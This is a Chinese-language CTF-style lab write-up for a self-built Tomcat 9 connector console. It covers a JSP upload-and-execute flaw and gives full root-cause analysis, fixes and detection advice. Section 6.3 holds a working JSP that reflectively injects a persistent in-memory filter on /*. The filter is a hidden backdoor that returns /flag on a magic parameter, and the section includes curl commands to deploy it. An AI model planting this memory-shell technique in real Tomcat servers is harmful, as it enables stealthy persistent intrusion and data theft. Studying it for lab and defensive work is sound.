# WriteUp · 40 Anvil Ops 连接器管理（Filter 驻留形态）

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Anvil Ops 运维中台 · 连接器管理台（自建；页面按 Tomcat Manager 9.0.120 形态实现，见 §9） |
| 栈 | Java 17 + Servlet 3.1 + Tomcat 9（`tomcat:9.0-jdk17-temurin`）；过滤器通过容器内部的 `FilterDef`/`FilterMap`/`filterConfigs` 装配 |
| 容器端口 | 宿主 `127.0.0.1:18240` → 容器 `8080` |
| 镜像名 | `upload-labs-next/anvil-40:1` |
| flag 环境变量 | `PALA_FLAG` / `LAB_FLAG`，入口脚本写入 `/flag`，权限 444 |
| 演示账号 | `appdev` / `Anvil@2026`（许澄） |
| 运行时目录 | 控制台应用根 `$CATALINA_HOME/webapps/ROOT`，探针目录 `webapps/ROOT/probes` |
| 验收断言 | `checks/solve.sh` 六段 + 清理段（结果见 `docs/progress-anvil.md`） |

## 2. 环境与启动

```bash
docker compose -f systems/anvil-ops/levels/40-connector-console/docker/docker-compose.yaml build
LAB_PORT=18240 docker compose -f systems/anvil-ops/levels/40-connector-console/docker/docker-compose.yaml up -d
LAB_PORT=18240 bash systems/anvil-ops/levels/40-connector-console/checks/solve.sh
docker compose -f systems/anvil-ops/levels/40-connector-console/docker/docker-compose.yaml down -v
```

构建阶段编译共享外壳 `shell/java` 与 `src/src/conn`，把 `src/web` 覆盖到 `webapps/ROOT`，复制 `shell/assets/manager.css`；入口脚本清掉上一轮遗留的探针页面。

## 3. 业务链路

1. `/manager/html/login` 登录 → `/manager/html`：连接器表（编号、探针路径、清理状态、最近探测结果）、部署区、当前过滤链摘要、请求计数、清理记录、平台信息。
2. 部署：上传 `.jsp` 探针页面 → 平台把页面写进 `webapps/ROOT/probes/<编号>-<随机串>.jsp` → 用内部 HTTP 请求带一次性 `token` 跑一次探测 → 记录状态码、字节数、耗时 → 删除探针文件，文件名不回显。
3. `/manager/html/filters`：直接读容器里的 `StandardContext.findFilterDefs()`/`findFilterMaps()`，列出过滤器名、实现类、URL 映射。
4. `/manager/html/cleanup`：清理记录与遗留探针；`/manager/html/status`：过滤器数量、连接器目录数、累计请求。

## 4. 相关源码

| 文件 | 行 | 说明 |
|---|---|---|
| `src/src/conn/DeployServlet.java` | 38 | 探针页面只校验后缀是 `.jsp` |
| `src/src/conn/DeployServlet.java` | 45–50 | 写入 `webapps/ROOT/probes/<编号>-<随机串>.jsp` |
| `src/src/conn/DeployServlet.java` | 57–66 | 内部请求执行探针，只记录状态码与字节数 |
| `src/src/conn/DeployServlet.java` | 76 | 探测后删除探针文件 |
| `src/src/conn/FiltersServlet.java` | 25、53 | 过滤链页读 `findFilterDefs`/`findFilterMaps` |
| `src/src/conn/Ctx.java` | 15–25 | 反射取 `StandardContext` |
| `src/src/conn/Boot.java` | 18–32 | 启动时清空探针目录 |
| `src/src/conn/CountingListener.java` | 12–21 | 请求计数 |
| `docker/docker-entrypoint.sh` | 14 | 每次启动清理探针页面 |

## 5. 根因

两件事叠在一起：

1. **探针页面被当作代码执行**：平台只按后缀收 `.jsp`，写进自己的文档根后立刻用内部请求执行一次。执行权是平台主动给的，但它给出的前提是「页面只做健康检查」。任何能在容器里跑的页面都能拿到 `ServletContext`。
2. **过滤器装配与文件生命周期脱钩**：`ServletContext.addFilter` 只能在应用初始化阶段调用，运行期要装过滤器必须写容器内部结构——`FilterDef`（名字 + 实现类 + 实例）、`FilterMap`（映射到 `/*`）、`ApplicationFilterConfig`，再放进 `StandardContext.filterConfigs`。装好之后它属于运行中的 context，与磁盘上的文件无关：删除探针页面、甚至卸载别的 context，过滤器都还在，直到容器重启重新装配。

于是一个页面就能这样落地：用自己的 `ServletContext` 反射拿到 `StandardContext`，再通过 `Host.findChild("")` 拿到控制台自己的 context，把 `probeGuard` 装进去并映射到 `/*`；之后每个请求都过它。过滤器在带特定参数时直接读 `/flag` 并返回，普通请求照常放行——所以管理台仍然可用，只有在带上那个参数时才暴露。

探针页面随即被删除，文件没了，过滤器还在；重启容器，过滤器链回到内置的两个（`Tomcat WebSocket (JSR356) Filter`、`encoding`）。

## 6. 复现步骤

### 6.1 正常业务

```bash
curl -sS -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18240/manager/html          # 302
curl -sS -c cj -b cj -o /dev/null -w '%{http_code}\n' \
  -d 'username=appdev&password=Anvil%402026' http://127.0.0.1:18240/manager/html/login  # 302
curl -sS -c cj -b cj http://127.0.0.1:18240/manager/html/filters | grep -o 'encoding'
# encoding

printf '<%% out.print("connector probe ok"); %%>' > ok.jsp
curl -sS -c cj -b cj -o /dev/null -w '%{http_code}\n' -F 'probeFile=@ok.jsp;filename=probe.jsp' \
  http://127.0.0.1:18240/manager/html/deploy                                          # 302
# 详情页显示 HTTP 200、响应字节数；探针目录已清空
```

### 6.2 负对照

```bash
# 未登录部署/看过滤链
curl -sS -o /dev/null -w '%{http_code}\n' -F 'probeFile=@ok.jsp;filename=probe.jsp' \
  http://127.0.0.1:18240/manager/html/deploy                                          # 401
curl -sS -o /dev/null -w '%{http_code}\n' http://127.0.0.1:18240/manager/html/filters  # 302

# 后缀不是 .jsp：403，且探针目录没有新文件
curl -sS -c cj -b cj -o /dev/null -w '%{http_code}\n' -F 'probeFile=@probe.txt;filename=probe.txt' \
  http://127.0.0.1:18240/manager/html/deploy                                          # 403

# 只做探测的页面：探测成功，但过滤链里没有新过滤器，特殊参数也取不到额外内容
```

### 6.3 预期利用

探针页面（`checks/solve.sh` 里的 `probe-inject.jsp` 与此一致）：

```jsp
<%@ page import="java.lang.reflect.*,java.util.*,javax.servlet.*,org.apache.catalina.*,org.apache.catalina.core.*,org.apache.tomcat.util.descriptor.web.*" %>
<%! public static class G implements javax.servlet.Filter {
  public void init(FilterConfig c) {}
  public void doFilter(ServletRequest rq, ServletResponse rp, FilterChain ch) throws java.io.IOException, javax.servlet.ServletException {
    if ("1".equals(rq.getParameter("probe_ok"))) {
      String f = new String(java.nio.file.Files.readAllBytes(java.nio.file.Paths.get("/flag")), "UTF-8").trim();
      rp.getWriter().print("FILTER-OK[" + f + "]");
      return;
    }
    ch.doFilter(rq, rp);
  }
  public void destroy() {}
} %>
<%
  ServletContext sc = getServletContext();
  Field f1 = sc.getClass().getDeclaredField("context"); f1.setAccessible(true);
  Object appCtx = f1.get(sc);
  Field f2 = appCtx.getClass().getDeclaredField("context"); f2.setAccessible(true);
  StandardContext root = (StandardContext) ((Host) ((StandardContext) f2.get(appCtx)).getParent()).findChild("");
  FilterDef def = new FilterDef();
  def.setFilterName("probeGuard");
  def.setFilter(new G());
  def.setFilterClass(G.class.getName());
  root.addFilterDef(def);
  FilterMap map = new FilterMap();
  map.setFilterName("probeGuard");
  map.addURLPattern("/*");
  root.addFilterMap(map);
  Constructor<?> c = Class.forName("org.apache.catalina.core.ApplicationFilterConfig")
      .getDeclaredConstructor(Context.class, FilterDef.class);
  c.setAccessible(true);
  Field f3 = StandardContext.class.getDeclaredField("filterConfigs"); f3.setAccessible(true);
  ((Map) f3.get(root)).put("probeGuard", c.newInstance(root, def));
  out.print("connector probe ok");
%>
```

```bash
curl -sS -c cj -b cj -o /dev/null -w '%{http_code}\n' -F 'probeFile=@probe-inject.jsp;filename=probe.jsp' \
  http://127.0.0.1:18240/manager/html/deploy                                          # 302
curl -sS -c cj -b cj http://127.0.0.1:18240/manager/html/filters | grep -o 'probeGuard'
# probeGuard org.apache.jsp.probes._<编号>_<随机串>_jsp$G /*
docker exec <容器> ls /usr/local/tomcat/webapps/ROOT/probes      # 空：探针文件已删除
curl -sS -c cj -b cj 'http://127.0.0.1:18240/manager/html?probe_ok=1'
```

实际输出：

```
FILTER-OK[<注入的 flag>]
```

重启容器后再请求同一地址：返回的是正常的管理台页面，过滤链里只剩内置过滤器。

## 7. flag 获取与验证

```
<注入的 flag>
```

出现在 `GET /manager/html?probe_ok=1` 的响应里（由驻留的过滤器返回）。`checks/solve.sh` 第 [3] 段用 `grep -a -c` 与 `$FLAG` 逐字符比对，并与容器内 `cat /flag` 的结果对照；第 [6] 段在重启前后各取一次做对照。

## 8. 修复建议

1. **不要执行上传物**：健康探测应当是平台内置的、参数化的检查（HTTP 端点、端口、TLS 握手），而不是「把用户提供的页面放进文档根再请求它」。
2. **探针与文档根隔离**：探针文件应落在 Web 根之外，由平台自己的代码解释，而不是交给容器的 JSP 引擎。
3. **过滤链只从部署描述装配**：运行期不应允许修改 `filterDefs`/`filterConfigs`；管理台只读。
4. **可观测**：过滤链变化要有审计；运行期新增/替换过滤器在正常运维里几乎不会发生。
5. **最小权限**：容器进程不应对 `/flag` 可读；应用与目标文件之间用挂载权限隔离。

## 9. 与真实来源的差异声明

- **不是某产品的漏洞复现**：本关是自建的连接器管理台；参考材料是 FreeBuf 报告 [72] 与 Tomcat 源码里「Filter 型内存驻留」的现象，机制在本机 Tomcat 9.0.120 上实测（`docs/evidence/anvil-filter.md`，含同 context、跨 context、卸载后仍生效、重启后消失四组原始输出）。
- **工具名与界面是自建的**：Tomcat Manager 的页面形态只作视觉参照（`docs/evidence/tomcat-manager.md`），管理台功能、连接器概念、探测流程都是本关设计。
- **机制用的是容器内部结构**：`FilterDef`/`FilterMap`/`ApplicationFilterConfig`/`StandardContext.filterConfigs` 属于 Tomcat 内部 API，不是 Servlet 规范；Tomcat 9.0.120 实测可用，Tomcat 10/11 未测。
- **已知旁路**：探针页面一旦执行就等于拿到容器内的执行能力，直接往文档根写一个页面也能取到同样结果。本关把探针文件名改成一次性随机串且不回显，使「回读探针页面」这条捷径不可用，但「上传即执行」这个前提本身就是考点，不隐瞒。
- **跨 context 的边界**：本关的过滤器装在控制台自己的 context 里，所以过滤器代码在容器重启前一直有效。实测里另有一条跨 context 的路径（把过滤器装进别的 context、再卸载来源 context），但它会在来源 context 停止后因类加载器关闭而无法再解析新类，因此没有作为本关设计。

## 10. 检测与防御视角

- 审计：探针上传（`.jsp` 后缀 + 内容里出现反射、`getDeclaredField`、`FilterDef` 一类符号）应直接拒绝并告警。
- 运行期观察：`/manager/html/filters` 里出现来源不是 `conf/web.xml`、不是应用 `web.xml` 的过滤器，且实现类是 `org.apache.jsp.*`，基本可以判定为内存驻留。
- 响应特征：同一路径在带某个固定参数时返回完全不同的内容，是过滤器劫持的典型表现。
- 防御层次：不执行上传物 → 探针与文档根隔离 → 过滤链只读装配 → 变更审计 → 最小权限。
